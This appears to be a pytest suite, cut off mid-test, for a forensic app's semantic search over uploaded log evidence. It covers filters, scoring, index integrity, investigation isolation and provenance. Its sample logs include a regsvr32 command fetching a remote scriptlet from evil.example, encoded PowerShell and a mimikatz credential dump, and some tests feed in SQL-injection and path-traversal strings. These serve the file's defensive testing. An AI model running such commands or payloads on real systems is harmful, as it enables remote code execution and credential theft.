"""Phase 2.3 - semantic retrieval tests.

Phase 1 records come exclusively from real uploads through the real API (parse -> normalize ->
persist -> entity/relationship extraction), then are indexed by the real Phase 2.2 service into
a real FAISS file. The embedding model is the tiny, locally built sentence-transformers model
from conftest, so the suite is offline and fast.

WHAT THESE TESTS DO AND DO NOT PROVE
  * They prove the pipeline: the query is embedded by the configured model, the right vectors are
    searched (filters applied BEFORE ranking, one investigation only), scores are the true cosine
    similarities, and results resolve to real, verified Phase 1 records and the original artifact.
  * They do NOT prove embedding QUALITY. The tiny model is randomly initialised, so "relevant"
    below means "the document whose text the query repeats". Genuine semantic relevance with the
    real default model is checked by the opt-in `real_model` test at the bottom, which was not
    run in the environment this session was developed in (no access to model weights).
  * Filter expectations are computed independently in Python from persisted rows (an oracle),
    not by re-running the retriever's own SQL.
A few tests mutate or delete PERSISTED Phase 1 rows on purpose to prove drift is reported.
"""
import hashlib
import io
import math
import os

import faiss
import numpy as np
import pytest
from pydantic import ValidationError

from app.api.vector_index import get_embedder
from app.core.config import get_settings
from app.database import SessionLocal
from app.main import app
from app.models.evidence_file import EvidenceFile
from app.models.forensic_event import ForensicEvent
from app.models.investigation import Investigation
from app.models.relationship import Relationship
from app.models.vector_index import VectorIndex, VectorIndexEntry
from app.schemas.semantic_search import MAX_QUERY_CHARS, MAX_TOP_K, SemanticQuery, SemanticSearchRequest
from app.schemas.vector_document import hash_text, make_document_id
from app.services.embedding_service import (
    EmbeddingError,
    EmbeddingModelLoadError,
    EmbeddingService,
    get_embedding_service,
)
from app.services.retrieval.hybrid_retriever import HybridRetriever
from app.services.retrieval.semantic_retriever import (
    InvestigationAccessDeniedError,
    InvestigationNotFoundError,
    SemanticRetriever,
)
from app.services.retrieval.vector_retriever import VectorRetriever
from app.services.vector_document_service import build_documents_for_investigation
from app.services.vector_index_service import (
    DIMENSION_MISMATCH,
    MISSING_INDEX,
    MISSING_INDEX_FILE,
    MISSING_SOURCE_RECORD,
    MODEL_MISMATCH,
    STALE_METADATA,
    IndexCorruptError,
    IndexDimensionMismatchError,
    IndexMissingError,
    IndexModelMismatchError,
    IndexStaleError,
    MissingSourceRecordError,
    VectorIndexService,
)
from app.services.vector_text import event_to_text

LOG_A = (
    b"2026-02-04T09:00:00 HOST-E event_type=login_success user=erin source_ip=10.0.0.5\n"
    b"2026-02-04T09:01:00 HOST-E event_type=process_creation user=erin process=regsvr32.exe "
    b'parent_process=explorer.exe cmd="regsvr32.exe /s /u /i:http://evil.example/a.sct scrobj.dll"\n'
)
JSON_B = (
    b'[{"timestamp": "2026-02-01T10:00:00Z", "host": "HOST-A", "user": "alice", '
    b'"event_type": "process_creation", "process_name": "powershell.exe", '
    b'"parent_process": "winword.exe", "command_line": "powershell -enc AAAA", '
    b'"destination_ip": "203.0.113.9", "sha256": "deadbeef"}]'
)
CSV_C = (
    b"timestamp,host,user,event_type,process_name,parent_process,command_line,destination_ip\n"
    b"2026-02-02T10:00:00Z,HOST-B,bob,process_creation,cmd.exe,explorer.exe,cmd.exe /c whoami,\n"
    b"2026-02-02T10:05:00Z,HOST-B,bob,network_connection,,,,203.0.113.44\n"
)
# Content that exists ONLY in the "other" investigation of the isolation tests.
JSON_OTHER = (
    b'[{"timestamp": "2026-03-01T08:00:00Z", "host": "HOST-Z", "user": "zed", '
    b'"event_type": "process_creation", "process_name": "mimikatz.exe", '
    b'"parent_process": "cmd.exe", "command_line": "mimikatz.exe sekurlsa::logonpasswords"}]'
)
UPLOADS = {"a.log": LOG_A, "b.json": JSON_B, "c.csv": CSV_C, "z.json": JSON_OTHER}

ANY = {"min_score": 0.0, "top_k": MAX_TOP_K}  # "give me everything the filters allow"


class SpyEmbedder(EmbeddingService):
    """A real EmbeddingService that records every batch of texts it is asked to embed."""

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.seen: list[list[str]] = []

    def embed_texts(self, texts):
        texts = list(texts)
        self.seen.append(texts)
        return super().embed_texts(texts)


class ExplodingEmbedder(SpyEmbedder):
    def embed_texts(self, texts):
        raise EmbeddingError("simulated embedding backend failure")


@pytest.fixture(scope="module")
def embedder(tiny_model_dir):
    svc = SpyEmbedder(model_name=tiny_model_dir, device="cpu", batch_size=8)
    svc.load()
    return svc


@pytest.fixture()
def spy(embedder):
    embedder.seen.clear()
    return embedder


@pytest.fixture()
def db():
    s = SessionLocal()
    try:
        yield s
    finally:
        s.close()


@pytest.fixture()
def idx():
    return VectorIndexService()


@pytest.fixture()
def retriever():
    return SemanticRetriever()


@pytest.fixture()
def new_case(client, make_user, login):
    def _new(user=None, name="Retrieval Test"):
        user = user or make_user()
        headers = login(user.email)
        r = client.post("/api/investigations", json={"case_name": name}, headers=headers)
        assert r.status_code == 201, r.text
        return headers, r.json()["id"]

    return _new


@pytest.fixture()
def upload(client):
    def _up(headers, inv_id, name):
        r = client.post(
            f"/api/investigations/{inv_id}/evidence/upload",
            files={"file": (name, io.BytesIO(UPLOADS[name]), "application/octet-stream")}, headers=headers,
        )
        assert r.status_code in (200, 201), r.text

    return _up


@pytest.fixture()
def case(new_case, upload, db, idx, embedder):
    """An investigation built from real uploads (5 events + their relationships) with a real index."""
    headers, inv_id = new_case()
    for name in ("a.log", "b.json", "c.csv"):
        upload(headers, inv_id, name)
    idx.build_index(db, inv_id, embedder)
    return headers, inv_id


def owner_of(db, inv_id) -> str:
    return db.get(Investigation, inv_id).owner_id


def search(db, retriever, embedder, inv_id, **kw):
    req = SemanticSearchRequest(investigation_id=inv_id, **kw)
    return retriever.search(db, req, requester_id=owner_of(db, inv_id), embedder=embedder)


def event_by(db, inv_id, **attrs) -> ForensicEvent:
    q = db.query(ForensicEvent).filter_by(investigation_id=inv_id, **attrs)
    rows = q.all()
    assert len(rows) == 1, (attrs, len(rows))
    return rows[0]


def oracle(db, inv_id, *, start=None, end=None, severity=None, event_type=None, host=None, user=None, source_type=None) -> set[str]:
    """Expected source_ids, computed in plain Python from persisted rows (independent of the retriever's SQL)."""
    docs = build_documents_for_investigation(db, inv_id).documents
    events = {e.id: e for e in db.query(ForensicEvent).filter_by(investigation_id=inv_id)}
    out = set()
    for d in docs:
        ev = events[d.event_id]
        if source_type and d.source_type not in source_type:
            continue
        if start and not (ev.timestamp and ev.timestamp >= start):
            continue
        if end and not (ev.timestamp and ev.timestamp <= end):
            continue
        if severity and ev.severity not in severity:
            continue
        if event_type and (ev.event_type or "").lower() != event_type.lower():
            continue
        if host and (ev.host or "").lower() != host.lower():
            continue
        if user and (ev.user or "").lower() != user.lower():
            continue
        out.add(d.source_id)
    return out


# =============================================================================================== #
# 1. A semantic query returns the relevant indexed fixture
# =============================================================================================== #
def test_query_returns_the_indexed_document_it_describes(db, retriever, embedder, case):
    _, inv_id = case
    target = event_by(db, inv_id, host="HOST-E", event_type="process_creation")
    res = search(db, retriever, embedder, inv_id, query=event_to_text(target), min_score=0.0, top_k=5)

    top = res.results[0]
    assert (top.rank, top.source_type, top.source_id, top.event_id) == (1, "forensic_event", target.id, target.id)
    assert top.content == event_to_text(target)  # the real indexed text, verbatim
    assert "regsvr32.exe" in top.content
    assert (top.host, top.user, top.event_type, top.severity) == ("HOST-E", "erin", "process_creation", target.severity)
    assert top.timestamp == target.timestamp and top.investigation_id == inv_id
    assert res.embedding_model == embedder.info.model_id and res.empty_reason is None
    # A different fixture is retrieved by ITS text: the result follows the query, not a fixed answer.
    other = event_by(db, inv_id, host="HOST-A")
    assert search(db, retriever, embedder, inv_id, query=event_to_text(other), min_score=0.0, top_k=1).results[0].source_id == other.id


def test_results_are_actual_indexed_documents_only(db, retriever, embedder, case, idx):
    _, inv_id = case
    res = search(db, retriever, embedder, inv_id, query="powershell", **ANY)
    indexed = {e.source_id for e in idx.list_entries(db, inv_id)}
    assert res.results and {r.source_id for r in res.results} <= indexed
    assert res.index_document_count == len(indexed) == res.result_count  # min_score=0 and k>=docs -> every document


# =============================================================================================== #
# 2. Similarity scores exist and are the real cosine similarities
# =============================================================================================== #
def test_scores_are_real_cosine_similarities_in_descending_order(db, retriever, embedder, case):
    _, inv_id = case
    res = search(db, retriever, embedder, inv_id, query="encoded powershell launched from winword", **ANY)
    scores = [r.similarity_score for r in res.results]
    assert scores and all(isinstance(s, float) and -1.0 <= s <= 1.0 for s in scores)
    assert scores == sorted(scores, reverse=True)
    assert len(set(round(s, 6) for s in scores)) > 1  # not a constant placeholder

    q = np.array(embedder.embed_text("encoded powershell launched from winword"))
    for r in res.results:  # independent recomputation from the embedding model
        d = np.array(embedder.embed_text(r.content))
        assert r.similarity_score == pytest.approx(float(q @ d), abs=1e-4)


def test_identical_text_scores_one(db, retriever, embedder, case):
    _, inv_id = case
    target = event_by(db, inv_id, host="HOST-A")
    top = search(db, retriever, embedder, inv_id, query=event_to_text(target), top_k=1).results[0]
    assert top.source_id == target.id and top.similarity_score == pytest.approx(1.0, abs=1e-4)


# =============================================================================================== #
# 3. Top-k
# =============================================================================================== #
def test_top_k_limits_results_and_keeps_the_best_first(db, retriever, embedder, case):
    _, inv_id = case
    total = len(build_documents_for_investigation(db, inv_id).documents)
    assert total > 5
    ranked = [r.source_id for r in search(db, retriever, embedder, inv_id, query="whoami", **ANY).results]
    assert len(ranked) == total
    for k in (1, 2, 5):
        got = search(db, retriever, embedder, inv_id, query="whoami", min_score=0.0, top_k=k)
        assert got.result_count == len(got.results) == k and got.top_k == k
        assert [r.source_id for r in got.results] == ranked[:k]  # the best k, in the same order
        assert [r.rank for r in got.results] == list(range(1, k + 1))
    assert search(db, retriever, embedder, inv_id, query="whoami", min_score=0.0, top_k=MAX_TOP_K).result_count == total  # k > docs


def test_top_k_bounds_are_enforced():
    for bad in (0, -1, MAX_TOP_K + 1, 10_000, 2.5, "5", True):
        with pytest.raises(ValidationError):
            SemanticQuery(query="x", top_k=bad)
    assert SemanticQuery(query="x").top_k == 10 and SemanticQuery(query="x", top_k=MAX_TOP_K).top_k == MAX_TOP_K


# =============================================================================================== #
# 4. Filters (pre-ranking, from persisted metadata)
# =============================================================================================== #
def _ids(res):
    return {r.source_id for r in res.results}


@pytest.mark.parametrize(
    "filters",
    [
        {"host": "HOST-B"},
        {"host": "host-b"},  # case-insensitive
        {"user": "erin"},
        {"event_type": "process_creation"},
        {"severity": ["critical"]},
        {"severity": ["high", "medium"]},
        {"source_type": ["relationship"]},
        {"source_type": ["forensic_event"]},
        {"host": "HOST-B", "event_type": "network_connection"},
        {"host": "HOST-B", "severity": ["critical"]},  # combination that matches nothing
    ],
)
def test_each_filter_returns_exactly_the_matching_documents(db, retriever, embedder, case, filters):
    _, inv_id = case
    expected = oracle(db, inv_id, **filters)
    res = search(db, retriever, embedder, inv_id, query="process", **ANY, **filters)
    assert _ids(res) == expected
    assert res.candidates_considered == len(expected)
    if not expected:
        assert res.results == [] and res.empty_reason == "no_documents_match_filters"


def test_time_range_filter(db, retriever, embedder, case):
    from datetime import datetime, timezone

    _, inv_id = case
    start = datetime(2026, 2, 2, 0, 0, tzinfo=timezone.utc)
    end = datetime(2026, 2, 2, 23, 59, 59, tzinfo=timezone.utc)
    expected = oracle(db, inv_id, start=start, end=end)
    assert expected  # Feb 2 holds bob's events
    res = search(db, retriever, embedder, inv_id, query="process", start_time=start, end_time=end, **ANY)
    assert _ids(res) == expected and all(r.timestamp and start <= r.timestamp <= end for r in res.results)

    # naive datetimes are UTC; bounds are inclusive; open-ended ranges work
    exact = event_by(db, inv_id, host="HOST-A").timestamp
    at = search(db, retriever, embedder, inv_id, query="x", start_time=exact.replace(tzinfo=None), end_time=exact, **ANY)
    assert _ids(at) == oracle(db, inv_id, start=exact, end=exact) and at.result_count > 0
    only_start = search(db, retriever, embedder, inv_id, query="x", start_time=datetime(2026, 2, 4, tzinfo=timezone.utc), **ANY)
    assert _ids(only_start) == oracle(db, inv_id, start=datetime(2026, 2, 4, tzinfo=timezone.utc))
    none = search(db, retriever, embedder, inv_id, query="x", start_time=datetime(2030, 1, 1, tzinfo=timezone.utc), **ANY)
    assert none.results == [] and none.empty_reason == "no_documents_match_filters"


def test_filters_are_applied_before_ranking_not_after(db, retriever, embedder, case):
    """The globally best match is in HOST-A. With host=HOST-B and top_k=1 a post-filter would return
    nothing; a pre-filter returns the best HOST-B document."""
    _, inv_id = case
    best = event_by(db, inv_id, host="HOST-A")
    unfiltered = search(db, retriever, embedder, inv_id, query=event_to_text(best), min_score=0.0, top_k=1)
    assert unfiltered.results[0].source_id == best.id

    filtered = search(db, retriever, embedder, inv_id, query=event_to_text(best), min_score=0.0, top_k=1, host="HOST-B")
    assert filtered.result_count == 1
    assert filtered.results[0].host == "HOST-B" and filtered.results[0].source_id != best.id
    assert filtered.candidates_considered == len(oracle(db, inv_id, host="HOST-B")) > 1


def test_filter_values_are_never_interpolated_into_queries(db, retriever, embedder, case):
    _, inv_id = case
    for hostile in ("' OR '1'='1", "HOST-B' --", "%", "HOST-%", "_"):
        res = search(db, retriever, embedder, inv_id, query="x", host=hostile, **ANY)
        assert res.results == [] and res.empty_reason == "no_documents_match_filters", hostile


def test_filters_echo_what_was_applied(db, retriever, embedder, case):
    _, inv_id = case
    res = search(db, retriever, embedder, inv_id, query="x", host=" HOST-B ", severity=["low", "low"], **ANY)
    assert res.filters.host == "HOST-B" and res.filters.severity == ["low"] and res.filters.user is None


# =============================================================================================== #
# 5. No-result behaviour
# =============================================================================================== #
def test_nothing_above_the_threshold_is_an_honest_empty_result(db, retriever, embedder, case):
    _, inv_id = case
    res = search(db, retriever, embedder, inv_id, query="quarterly marketing budget spreadsheet", min_score=0.999, top_k=10)
    assert res.results == [] and res.result_count == 0
    assert res.empty_reason == "no_results_above_min_score"
    assert res.candidates_considered == res.index_document_count > 0  # documents existed; none were relevant enough
    assert res.min_score == 0.999  # the threshold was not relaxed to find something


def test_default_threshold_comes_from_settings_and_is_reported(db, retriever, embedder, case, monkeypatch):
    _, inv_id = case
    monkeypatch.setattr(get_settings(), "retrieval_min_score", 0.9999)
    res = search(db, retriever, embedder, inv_id, query="quarterly marketing budget spreadsheet")
    assert res.min_score == 0.9999 and res.results == [] and res.empty_reason == "no_results_above_min_score"
    # an explicit per-request value wins over the setting
    assert search(db, retriever, embedder, inv_id, query="quarterly marketing budget spreadsheet", min_score=0.0).results


def test_empty_investigation_index_returns_empty_not_an_error(db, retriever, embedder, idx, new_case):
    _, inv_id = new_case()
    idx.build_index(db, inv_id, embedder)  # a real, valid index over zero records
    res = search(db, retriever, embedder, inv_id, query="anything", **ANY)
    assert res.results == [] and res.empty_reason == "index_empty" and res.index_document_count == 0


def test_empty_results_contain_no_example_or_random_data(db, retriever, embedder, case):
    _, inv_id = case
    res = search(db, retriever, embedder, inv_id, query="x", host="NO-SUCH-HOST", **ANY)
    assert res.model_dump()["results"] == []


# =============================================================================================== #
# 6. Missing / incompatible / inconsistent index
# =============================================================================================== #
def test_missing_index_is_reported_not_empty(db, retriever, embedder, new_case, upload):
    headers, inv_id = new_case()
    upload(headers, inv_id, "b.json")  # real evidence exists, but nothing was ever indexed
    with pytest.raises(IndexMissingError) as ei:
        search(db, retriever, embedder, inv_id, query="powershell", **ANY)
    assert {i.code for i in ei.value.issues} == {MISSING_INDEX}


def test_missing_index_is_reported_before_the_embedding_model_is_touched(db, retriever, new_case):
    _, inv_id = new_case()
    broken = EmbeddingService(model_name="/definitely/not/a/model", device="cpu")
    with pytest.raises(IndexMissingError):
        search(db, retriever, broken, inv_id, query="x")


def test_index_file_missing_on_disk_is_distinct_from_no_index(db, retriever, embedder, idx, case):
    _, inv_id = case
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    (idx.investigation_dir(inv_id) / rec.index_file).unlink()
    with pytest.raises(IndexMissingError) as ei:
        search(db, retriever, embedder, inv_id, query="x", **ANY)
    assert {i.code for i in ei.value.issues} == {MISSING_INDEX_FILE}


def test_corrupt_index_file_is_reported(db, retriever, embedder, idx, case):
    _, inv_id = case
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    path = idx.investigation_dir(inv_id) / rec.index_file
    path.write_bytes(path.read_bytes()[:-64])
    with pytest.raises(IndexCorruptError):
        search(db, retriever, embedder, inv_id, query="x", **ANY)


def test_index_built_with_another_model_is_rejected_not_searched(db, retriever, idx, case, tiny_model_dir_copy, tiny_model_dir_other_dim):
    _, inv_id = case  # indexed with the module `embedder` model
    same_dim_other_model = EmbeddingService(model_name=tiny_model_dir_copy, device="cpu")
    with pytest.raises(IndexModelMismatchError) as ei:
        search(db, retriever, same_dim_other_model, inv_id, query="x", **ANY)
    assert MODEL_MISMATCH in {i.code for i in ei.value.issues}

    other_dim = EmbeddingService(model_name=tiny_model_dir_other_dim, device="cpu")
    with pytest.raises((IndexModelMismatchError, IndexDimensionMismatchError)) as ei:
        search(db, retriever, other_dim, inv_id, query="x", **ANY)
    assert {i.code for i in ei.value.issues} & {MODEL_MISMATCH, DIMENSION_MISMATCH}


def test_stale_phase1_data_is_reported_not_silently_served(db, retriever, embedder, case):
    _, inv_id = case
    ev = event_by(db, inv_id, host="HOST-A")
    ev.command_line = "powershell -enc CHANGED-AFTER-INDEXING"  # a persisted Phase 1 change the index has not seen
    db.commit()
    with pytest.raises(IndexStaleError) as ei:
        search(db, retriever, embedder, inv_id, query="powershell", **ANY)
    assert STALE_METADATA in {i.code for i in ei.value.issues}
    assert make_document_id(inv_id, "forensic_event", ev.id) in ei.value.issues[0].document_ids


def test_deleted_phase1_source_is_reported(db, retriever, embedder, case):
    _, inv_id = case
    ev = event_by(db, inv_id, host="HOST-A")
    db.query(Relationship).filter(Relationship.source_event_id == ev.id).delete()
    db.delete(ev)
    db.commit()
    with pytest.raises(MissingSourceRecordError) as ei:
        search(db, retriever, embedder, inv_id, query="powershell", **ANY)
    assert MISSING_SOURCE_RECORD in {i.code for i in ei.value.issues}


# =============================================================================================== #
# 7. Invalid queries are rejected
# =============================================================================================== #
@pytest.mark.parametrize(
    "bad",
    [
        {"query": ""},
        {"query": "   \n\t "},
        {"query": "x" * (MAX_QUERY_CHARS + 1)},
        {"query": "bad\x00null"},
        {"query": "bell\x07char"},
        {"query": 123},
        {"query": None},
        {},
        {"query": "x", "min_score": 1.5},
        {"query": "x", "min_score": -0.1},
        {"query": "x", "min_score": float("nan")},
        {"query": "x", "severity": ["catastrophic"]},
        {"query": "x", "severity": []},
        {"query": "x", "source_type": ["entity"]},
        {"query": "x", "host": "   "},
        {"query": "x", "host": "h" * 256},
        {"query": "x", "user": "u\x00"},
        {"query": "x", "start_time": "not-a-date"},
        {"query": "x", "start_time": "2026-02-03T00:00:00Z", "end_time": "2026-02-02T00:00:00Z"},
        {"query": "x", "unknown_field": 1},
        {"query": "x", "investigation_id": "00000000-0000-0000-0000-000000000000"},  # comes from the URL only
    ],
)
def test_invalid_queries_are_rejected(bad):
    with pytest.raises(ValidationError):
        SemanticQuery(**bad)


def test_valid_query_is_normalised_and_boundaries_accepted():
    q = SemanticQuery(query="  find lateral movement \n", host=" H ", severity=["high", "high", "low"])
    assert q.query == "find lateral movement" and q.host == "H" and q.severity == ["high", "low"]
    assert SemanticQuery(query="x" * MAX_QUERY_CHARS).query
    assert SemanticQuery(query="multi\nline\ttext").query == "multi\nline\ttext"
    assert not SemanticQuery(query="x").has_filters and SemanticQuery(query="x", host="h").has_filters


def test_request_requires_a_real_investigation_id():
    for bad in ("", "not-a-uuid", "../../etc/passwd", "1234"):
        with pytest.raises(ValidationError):
            SemanticSearchRequest(investigation_id=bad, query="x")


def test_invalid_query_never_reaches_the_embedder(spy):
    with pytest.raises(ValidationError):
        SemanticSearchRequest(investigation_id="00000000-0000-0000-0000-000000000000", query="   ")
    assert spy.seen == []


# =============================================================================================== #
# 8. Investigation isolation
# =============================================================================================== #
def test_results_never_cross_investigations(db, retriever, embedder, idx, new_case, upload):
    h_a, inv_a = new_case(name="A")
    upload(h_a, inv_a, "z.json")  # mimikatz exists ONLY in A
    h_b, inv_b = new_case(name="B")
    upload(h_b, inv_b, "c.csv")
    idx.build_index(db, inv_a, embedder)
    idx.build_index(db, inv_b, embedder)

    a_event = event_by(db, inv_a, host="HOST-Z")
    a_ids = {d.source_id for d in build_documents_for_investigation(db, inv_a).documents}
    b_ids = {d.source_id for d in build_documents_for_investigation(db, inv_b).documents}
    assert a_ids.isdisjoint(b_ids)

    # Searching B with A's exact text: only B's records can come back (ALL of them, at min_score 0).
    res = search(db, retriever, embedder, inv_b, query=event_to_text(a_event), **ANY)
    assert _ids(res) == b_ids and not (_ids(res) & a_ids)
    assert all(r.investigation_id == inv_b and r.provenance.investigation_id == inv_b for r in res.results)
    assert "mimikatz" not in " ".join(r.content for r in res.results)

    # B holds no copy of A's text, so no B document is a near-exact match for it (true for any model;
    # NOTE the tiny test model scores even unrelated logs ~0.95-0.999, so only near-1.0 is meaningful here).
    assert max(r.similarity_score for r in res.results) < 0.9999
    assert search(db, retriever, embedder, inv_b, query=event_to_text(a_event), min_score=0.9999).results == []
    # And A's metadata values do not exist from B's point of view.
    assert search(db, retriever, embedder, inv_b, query="x", host="HOST-Z", **ANY).results == []
    # The mirror image still works: A finds its own record at rank 1.
    assert search(db, retriever, embedder, inv_a, query=event_to_text(a_event), min_score=0.0, top_k=1).results[0].source_id == a_event.id


def test_identical_evidence_in_two_cases_resolves_to_each_cases_own_records(db, retriever, embedder, idx, new_case, upload):
    h_a, inv_a = new_case(name="A")
    h_b, inv_b = new_case(name="B")
    for h, inv in ((h_a, inv_a), (h_b, inv_b)):
        upload(h, inv, "b.json")
        idx.build_index(db, inv, embedder)
    ra = search(db, retriever, embedder, inv_a, query="powershell", **ANY)
    rb = search(db, retriever, embedder, inv_b, query="powershell", **ANY)
    assert ra.result_count == rb.result_count > 0
    assert _ids(ra).isdisjoint(_ids(rb))
    assert {r.evidence_id for r in ra.results}.isdisjoint({r.evidence_id for r in rb.results})
    for res, inv in ((ra, inv_a), (rb, inv_b)):
        for r in res.results:
            assert db.get(EvidenceFile, r.evidence_id).investigation_id == inv
            assert r.provenance.vector_document_id == make_document_id(inv, r.source_type, r.source_id)


def test_other_users_investigation_is_denied_and_unknown_one_is_not_found(db, retriever, embedder, case, make_user):
    _, inv_id = case
    intruder = make_user()
    req = SemanticSearchRequest(investigation_id=inv_id, query="powershell", **ANY)
    spy_calls = len(getattr(embedder, "seen", []))
    with pytest.raises(InvestigationAccessDeniedError):
        retriever.search(db, req, requester_id=intruder.id, embedder=embedder)
    with pytest.raises(InvestigationNotFoundError):
        retriever.search(
            db, SemanticSearchRequest(investigation_id="00000000-0000-4000-8000-000000000000", query="x"),
            requester_id=intruder.id, embedder=embedder,
        )
    assert len(embedder.seen) == spy_calls  # denied/unknown requests never reach the embedder or the index


# =============================================================================================== #
# 9. Provenance: result -> vector doc -> Phase 1 source -> evidence -> original artifact
# =============================================================================================== #
def test_every_result_is_traceable_to_the_original_artifact(client, db, retriever, embedder, idx, case):
    headers, inv_id = case
    res = search(db, retriever, embedder, inv_id, query="process connection login", **ANY)
    assert {r.source_type for r in res.results} == {"forensic_event", "relationship"}  # both kinds are exercised
    index = faiss.read_index(str(idx.investigation_dir(inv_id) / db.query(VectorIndex).filter_by(investigation_id=inv_id).one().index_file))

    for r in res.results:
        p = r.provenance
        # result -> vector document (deterministic id, persisted entry, the stored vector itself)
        assert p.vector_document_id == make_document_id(inv_id, r.source_type, r.source_id)
        entry = db.query(VectorIndexEntry).filter_by(investigation_id=inv_id, document_id=p.vector_document_id).one()
        assert (entry.vector_id, entry.source_type, entry.source_id, entry.event_id, entry.evidence_id) == (
            p.vector_id, r.source_type, r.source_id, r.event_id, r.evidence_id)
        assert p.text_sha256 == entry.text_sha256 == hash_text(r.content)
        assert p.embedding_model == entry.embedding_model == res.embedding_model and p.index_revision == res.index_revision
        np.testing.assert_allclose(index.reconstruct(p.vector_id), embedder.embed_text(r.content), atol=1e-4)

        # vector document -> Phase 1 source
        ev = db.get(ForensicEvent, p.event_id)
        assert ev is not None and ev.investigation_id == inv_id
        assert (p.source_file, p.raw_event_id) == (ev.source_file, ev.raw_event_id)
        if r.source_type == "relationship":
            rel = db.get(Relationship, p.relationship_id)
            assert rel.id == r.source_id and rel.source_event_id == ev.id and rel.investigation_id == inv_id
        else:
            assert p.relationship_id is None and r.source_id == ev.id

        # Phase 1 source -> evidence -> original artifact (byte-for-byte)
        evidence = db.get(EvidenceFile, p.evidence_id)
        assert ev.evidence_file_id == evidence.id and evidence.investigation_id == inv_id
        assert (p.evidence_sha256, p.evidence_filename) == (evidence.sha256, evidence.original_filename)
        assert evidence.original_filename == ev.source_file
        dl = client.get(p.evidence_download_path, headers=headers)
        assert dl.status_code == 200
        assert hashlib.sha256(dl.content).hexdigest() == p.evidence_sha256
        assert dl.content == UPLOADS[evidence.original_filename]


def test_results_do_not_expose_the_raw_event_payload(db, retriever, embedder, case):
    _, inv_id = case
    dumped = search(db, retriever, embedder, inv_id, query="powershell", **ANY).model_dump_json()
    assert "raw_event" not in dumped.replace("raw_event_id", "") and "stored_path" not in dumped


# =============================================================================================== #
# 10. The query is embedded with the configured model
# =============================================================================================== #
def test_query_is_embedded_once_by_the_supplied_model_and_verbatim(db, retriever, spy, case):
    _, inv_id = case
    spy.seen.clear()
    res = search(db, retriever, spy, inv_id, query="  lateral movement via psexec ", **ANY)
    assert spy.seen == [["lateral movement via psexec"]]  # one text: the (stripped) query, nothing added
    assert res.embedding_model == spy.info.model_id


def test_query_instruction_applies_to_queries_only(db, retriever, spy, case, monkeypatch):
    _, inv_id = case
    monkeypatch.setattr(get_settings(), "embedding_query_instruction", "Represent this query: ")
    spy.seen.clear()
    search(db, retriever, spy, inv_id, query="whoami", **ANY)
    assert spy.seen == [["Represent this query: whoami"]]


def test_default_embedder_is_built_from_settings_and_matches_the_index_end_to_end(
    client, db, new_case, upload, tiny_model_dir, monkeypatch
):
    """No dependency override: the API builds the index AND embeds the query with whatever
    EMBEDDING_MODEL_NAME is configured, and reports it."""
    app.dependency_overrides.pop(get_embedder, None)
    monkeypatch.setattr(get_settings(), "embedding_model_name", tiny_model_dir)
    get_embedding_service.cache_clear()
    try:
        assert get_embedding_service().info.model_id == tiny_model_dir
        headers, inv_id = new_case()
        upload(headers, inv_id, "b.json")
        assert client.post(f"/api/investigations/{inv_id}/vector-index/build", headers=headers).status_code == 200
        r = client.post(f"/api/investigations/{inv_id}/semantic-search", json={"query": "powershell", "min_score": 0.0}, headers=headers)
        assert r.status_code == 200, r.text
        body = r.json()
        assert body["embedding_model"] == tiny_model_dir == get_settings().embedding_model_name
        assert db.query(VectorIndex).filter_by(investigation_id=inv_id).one().embedding_model == tiny_model_dir
        assert body["result_count"] > 0
    finally:
        get_embedding_service.cache_clear()


def test_embedding_failure_is_an_error_not_an_empty_result(db, retriever, case, tiny_model_dir):
    _, inv_id = case
    exploding = ExplodingEmbedder(model_name=tiny_model_dir, device="cpu")
    with pytest.raises(EmbeddingError):
        search(db, retriever, exploding, inv_id, query="powershell")
    with pytest.raises(EmbeddingModelLoadError):
        search(db, retriever, EmbeddingService(model_name="/definitely/not/a/model", device="cpu"), inv_id, query="powershell")


# =============================================================================================== #
# Persistence: nothing is cached between searches
# =============================================================================================== #
def test_results_survive_a_fresh_service_instance(db, embedder, case):
    _, inv_id = case
    first = search(db, SemanticRetriever(VectorIndexService()), embedder, inv_id, query="whoami", **ANY)
    second = search(SessionLocal(), SemanticRetriever(VectorIndexService()), embedder, inv_id, query="whoami", **ANY)
    assert [(r.source_id, r.similarity_score) for r in first.results] == [(r.source_id, r.similarity_score) for r in second.results]


def test_a_sync_after_new_evidence_makes_it_searchable(db, retriever, embedder, idx, case, upload):
    headers, inv_id = case
    before = search(db, retriever, embedder, inv_id, query="mimikatz", **ANY).result_count
    upload(headers, inv_id, "z.json")
    assert search(db, retriever, embedder, inv_id, query="mimikatz", **ANY).result_count == before  # not indexed yet: honestly invisible
    idx.sync(db, inv_id, embedder)
    new_event = event_by(db, inv_id, host="HOST-Z")
    res = search(db, retriever, embedder, inv_id, query=event_to_text(new_event), min_score=0.0, top_k=1)
    assert res.index_document_count > before and res.results[0].source_id == new_event.id


# =============================================================================================== #
# API
# =============================================================================================== #
@pytest.fixture()
def api_embedder(embedder):
    app.dependency_overrides[get_embedder] = lambda: embedder
    yield embedder
    app.dependency_overrides.pop(get_embedder, None)


def _url(inv_id):
    return f"/api/investigations/{inv_id}/semantic-search"


def test_api_returns_results_with_the_documented_shape(client, db, case, api_embedder):
    headers, inv_id = case
    target = event_by(db, inv_id, host="HOST-E", event_type="process_creation")
    r = client.post(_url(inv_id), json={"query": event_to_text(target), "top_k": 3, "min_score": 0.0, "host": "HOST-E"}, headers=headers)
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["investigation_id"] == inv_id and body["top_k"] == 3 and body["result_count"] == len(body["results"]) == 3
    assert body["filters"]["host"] == "HOST-E" and body["empty_reason"] is None
    top = body["results"][0]
    assert top["source_id"] == target.id and top["similarity_score"] == pytest.approx(1.0, abs=1e-4)
    for key in ("rank", "source_type", "event_id", "evidence_id", "content", "timestamp", "severity", "provenance", "investigation_id"):
        assert key in top
    assert top["provenance"]["evidence_download_path"].startswith("/api/evidence/")


def test_api_empty_result_is_200_with_a_reason(client, case, api_embedder):
    headers, inv_id = case
    r = client.post(_url(inv_id), json={"query": "x", "host": "NO-SUCH-HOST"}, headers=headers)
    assert r.status_code == 200 and r.json()["results"] == [] and r.json()["empty_reason"] == "no_documents_match_filters"


def test_api_error_codes_are_distinguishable(client, db, case, new_case, make_user, login, api_embedder, idx, tiny_model_dir_copy):
    headers, inv_id = case
    body = {"query": "powershell"}

    assert client.post(_url(inv_id), json=body).status_code == 401  # unauthenticated

    intruder = login(make_user().email)
